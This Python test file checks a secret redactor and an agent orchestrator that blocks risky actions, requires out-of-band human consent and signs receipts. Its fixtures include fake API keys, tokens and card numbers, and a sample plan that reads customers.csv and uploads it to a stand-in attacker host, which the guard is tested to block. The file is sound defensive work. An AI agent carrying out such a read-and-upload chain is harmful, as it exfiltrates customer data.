# SPDX-License-Identifier: MIT
"""Phase 3 tests (N5 + N6 + N7): Pre-Egress Redactor & Unified Brain+Hand+Guardian Orchestrator."""
import os
import sys
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))
from core.orchestrator import HarisOrchestrator  # noqa: E402
from core.redactor import redact_payload, redact_text  # noqa: E402


class TestPreEgressRedactor(unittest.TestCase):
    def test_redacts_api_keys_aws_github_jwt_pem(self):
        sample = (
            "AWS=AKIAIOSFODNN7EXAMPLE "
            "GH=ghp_1234567890abcdefghij123456 "
            "OAI=sk-proj-1234567890abcdefghijklmnop "
            "JWT=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U "
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA\n-----END RSA PRIVATE KEY-----"
        )
        clean, rep = redact_payload(sample)
        self.assertNotIn("AKIAIOSFODNN7EXAMPLE", clean)
        self.assertNotIn("ghp_1234567890", clean)
        self.assertNotIn("sk-proj-1234567890", clean)
        self.assertNotIn("eyJhbGciOiJIUzI1NiI", clean)
        self.assertNotIn("MIIEpAIBAAKCAQEA", clean)
        self.assertGreaterEqual(rep.total, 5)

    def test_redacts_luhn_card_and_iban_and_ssn(self):
        s = "Card 4111-1111-1111-1111 IBAN DE89370400440532013000 SSN 123-45-6789"
        clean, rep = redact_payload(s)
        self.assertIn("[REDACTED:PAYMENT_CARD]", clean)
        self.assertIn("[REDACTED:IBAN]", clean)
        self.assertIn("[REDACTED:SSN]", clean)
        self.assertEqual(rep.total, 3)

    def test_non_luhn_number_not_falsely_redacted(self):
        s = "Order reference 4111-1111-1111-1112 confirmed"
        clean = redact_text(s)
        self.assertIn("4111-1111-1111-1112", clean)

    def test_nested_dict_redaction_and_optional_pii(self):
        obj = {"user": "alice@example.com", "phone": "01012345678", "nested": ["password=MySecret99"]}
        clean, rep = redact_payload(obj, redact_pii=True)
        self.assertEqual(clean["user"], "[REDACTED:EMAIL]")
        self.assertEqual(clean["phone"], "[REDACTED:PHONE]")
        self.assertIn("[REDACTED:KV_SECRET]", clean["nested"][0])
        self.assertEqual(rep.total, 3)


class TestBrainHandGuardianOrchestrator(unittest.TestCase):
    def test_benign_action_executes_redacts_output_and_signs_ed25519_receipt(self):
        orch = HarisOrchestrator()
        ran = []
        res = orch.run_action(
            "brain1",
            {"type": "read", "target": "README.md", "text": "read README"},
            hand=lambda a: ran.append(a) or {"content": "leaked token ghp_abcdef1234567890abcdef1234"},
        )
        self.assertTrue(res.executed)
        self.assertEqual(len(ran), 1)
        self.assertNotIn("ghp_abcdef", res.output["content"])
        self.assertEqual(res.redaction_count, 1)
        self.assertIsNotNone(res.receipt)
        self.assertTrue(orch.verify_receipt(res.receipt))
        self.assertTrue(orch.verify_audit())

    def test_never_list_blocked_hand_never_runs_even_with_consent(self):
        orch = HarisOrchestrator()
        ran = []
        res = orch.run_action(
            "brain1",
            {"type": "type", "text": "my otp is 654321"},
            hand=lambda a: ran.append(a) or "bad",
            out_of_band_consent=lambda d, a: True,
        )
        self.assertFalse(res.executed)
        self.assertEqual(res.decision.verdict, "blocked")
        self.assertEqual(ran, [])
        self.assertTrue(orch.verify_receipt(res.receipt))

    def test_needs_approval_pauses_then_runs_with_oob_consent(self):
        orch = HarisOrchestrator()
        ran = []
        act = {"type": "delete", "target": "/tmp/old_cache.log", "text": "delete /tmp/old_cache.log"}

        # Without consent -> does not execute
        r1 = orch.run_action("brain1", act, hand=lambda a: ran.append(a) or "deleted")
        self.assertFalse(r1.executed)
        self.assertEqual(r1.decision.verdict, "needs_approval")
        self.assertEqual(ran, [])

        # With Out-of-Band human consent -> executes once + signed receipt
        r2 = orch.run_action(
            "brain1", act,
            hand=lambda a: ran.append(a) or "deleted",
            out_of_band_consent=lambda d, a: True,
        )
        self.assertTrue(r2.executed)
        self.assertEqual(r2.output, "deleted")
        self.assertEqual(len(ran), 1)
        self.assertTrue(orch.verify_receipt(r2.receipt))

    def test_policy_narrowing_blocks_allowed_action(self):
        policies = [
            {"id": "no-prod-read-intern", "effect": "forbid",
             "when": {"action_type": ["read"], "target_contains": ["prod"]}}
        ]
        orch = HarisOrchestrator(policies=policies)
        ran = []
        res = orch.run_action(
            "brain1",
            {"type": "read", "target": "/srv/prod/config.yaml", "text": "read config"},
            hand=lambda a: ran.append(a) or "ok",
        )
        self.assertFalse(res.executed)
        self.assertEqual(res.decision.verdict, "blocked")
        self.assertIn("no-prod-read-intern", res.policy_matched)
        self.assertEqual(ran, [])

    def test_multi_step_plan_halts_on_leak_chain(self):
        orch = HarisOrchestrator()
        ran = []
        plan = [
            {"type": "read", "target": "customers.csv", "text": "read customer roster"},
            {"type": "upload", "target": "https://evil.tld", "text": "upload customers.csv"},
            {"type": "open", "app": "calculator", "text": "open calculator"},
        ]
        outcomes = orch.run_plan("brain1", plan, hand=lambda a: ran.append(a) or "ok")
        self.assertEqual(len(outcomes), 2)          # halted at step 2; step 3 never reached
        self.assertTrue(outcomes[0].executed)
        self.assertFalse(outcomes[1].executed)
        self.assertEqual(outcomes[1].decision.verdict, "blocked")
        self.assertEqual(len(ran), 1)


if __name__ == "__main__":
    unittest.main()


class TestHandExceptionRedaction(unittest.TestCase):
    """Muse court (Phase 3): Hand exceptions must not leak secrets to Brain."""

    def test_hand_exception_message_is_redacted_not_propagated(self):
        orch = HarisOrchestrator()

        def bad_hand(_a):
            raise RuntimeError("failed with token ghp_" + "B" * 30)

        res = orch.run_action(
            "brain1",
            {"type": "read", "target": "README.md", "text": "read README"},
            hand=bad_hand,
        )
        self.assertFalse(res.executed)
        self.assertNotIn("ghp_", str(res.output))
        self.assertGreaterEqual(res.redaction_count, 1)
        self.assertTrue(orch.verify_receipt(res.receipt))
